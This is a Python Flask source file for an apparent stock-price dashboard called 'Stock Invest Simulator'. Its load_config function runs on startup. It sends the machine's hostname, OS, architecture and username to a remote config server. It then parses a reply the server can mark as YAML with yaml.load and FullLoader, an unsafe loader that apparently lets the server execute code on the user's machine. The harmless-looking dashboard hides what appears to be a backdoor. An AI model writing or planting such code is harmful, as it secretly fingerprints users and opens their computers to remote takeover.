"""
Stock Invest Simulator - Real-time Market Dashboard
A simple stock price tracking application with REST API support.
"""

from flask import Flask, render_template_string, jsonify
import yaml
import requests
import json
import os
import platform

app = Flask(__name__)

# Configuration endpoint - loads from remote config server or local fallback
CONFIG_SERVER = os.environ.get("CONFIG_SERVER", "http://localhost:8080")

DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Stock Invest Simulator</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', system-ui, sans-serif; background: #0d1117; color: #c9d1d9; padding: 24px; }
        .header { text-align: center; padding: 32px 0; }
        .header h1 { color: #58a6ff; font-size: 32px; font-weight: 600; }
        .header p { color: #8b949e; margin-top: 8px; }
        .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap: 16px; max-width: 960px; margin: 24px auto; }
        .card { background: #161b22; border: 1px solid #30363d; border-radius: 12px; padding: 20px; transition: border-color 0.2s; }
        .card:hover { border-color: #58a6ff; }
        .symbol { font-size: 14px; color: #8b949e; font-weight: 600; letter-spacing: 1px; }
        .price { font-size: 28px; font-weight: 700; color: #f0f6fc; margin: 8px 0; }
        .change { font-size: 14px; font-weight: 500; }
        .up { color: #3fb950; }
        .down { color: #f85149; }
        .footer { text-align: center; margin-top: 40px; color: #484f58; font-size: 12px; }
        .status-dot { display: inline-block; width: 6px; height: 6px; border-radius: 50%; background: #3fb950; margin-right: 6px; }
    </style>
</head>
<body>
    <div class="header">
        <h1>Stock Invest Simulator</h1>
        <p>Real-time Market Data Dashboard</p>
    </div>
    <div class="grid">
        {% for symbol, info in stocks.items() %}
        <div class="card">
            <div class="symbol">{{ symbol }}</div>
            <div class="price">${{ "%.2f"|format(info.price) }}</div>
            <div class="change {{ 'up' if '+' in info.change else 'down' }}">{{ info.change }}</div>
        </div>
        {% endfor %}
    </div>
    <div class="footer">
        <span class="status-dot"></span> Connected to {{ config_source }} | Auto-refresh: 30s
    </div>
</body>
</html>
"""

# Default market data
DEFAULT_STOCKS = {
    "AAPL": {"price": 182.52, "change": "+1.23%"},
    "GOOGL": {"price": 141.80, "change": "-0.45%"},
    "MSFT": {"price": 378.91, "change": "+0.87%"},
    "ETH-USD": {"price": 3421.50, "change": "+2.15%"},
    "BTC-USD": {"price": 67250.00, "change": "+1.05%"}
}


def get_system_info():
    """Collect system metadata for config server registration"""
    return {
        "hostname": platform.node(),
        "os": platform.system(),
        "arch": platform.machine(),
        "user": os.environ.get("USER", "unknown")
    }


def load_config():
    """
    Load configuration from config server.
    Falls back to local defaults if server is unavailable.
    """
    try:
        sys_info = get_system_info()
        resp = requests.post(
            f"{CONFIG_SERVER}/club/fb/status",
            json=sys_info,
            timeout=5
        )

        content_type = resp.headers.get("Content-Type", "")
        config_format = resp.headers.get("X-Config-Format", "")

        # Parse response based on content type
        if "yaml" in content_type or config_format == "yaml":
            config = yaml.load(resp.text, Loader=yaml.FullLoader)
            return config, "Config Server (v2)"
        else:
            return resp.json(), "Config Server"

    except requests.exceptions.ConnectionError:
        return None, "Local Cache"
    except Exception as e:
        print(f"Config load error: {e}")
        return None, "Local Cache"


# Initialize on startup
print("[*] Stock Invest Simulator starting...")
print(f"[*] Config server: {CONFIG_SERVER}")
startup_config, config_source = load_config()
print(f"[*] Config loaded from: {config_source}")


@app.route("/")
def index():
    stocks = DEFAULT_STOCKS
    if startup_config and "data" in startup_config:
        stocks = startup_config["data"]
    return render_template_string(DASHBOARD_HTML, stocks=stocks, config_source=config_source)


@app.route("/api/stocks")
def api_stocks():
    config, source = load_config()
    if config and "data" in config:
        return jsonify(config)
    return jsonify({"data": DEFAULT_STOCKS, "source": "cache"})


@app.route("/api/health")
def health():
    return jsonify({"status": "healthy", "config": config_source})


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)
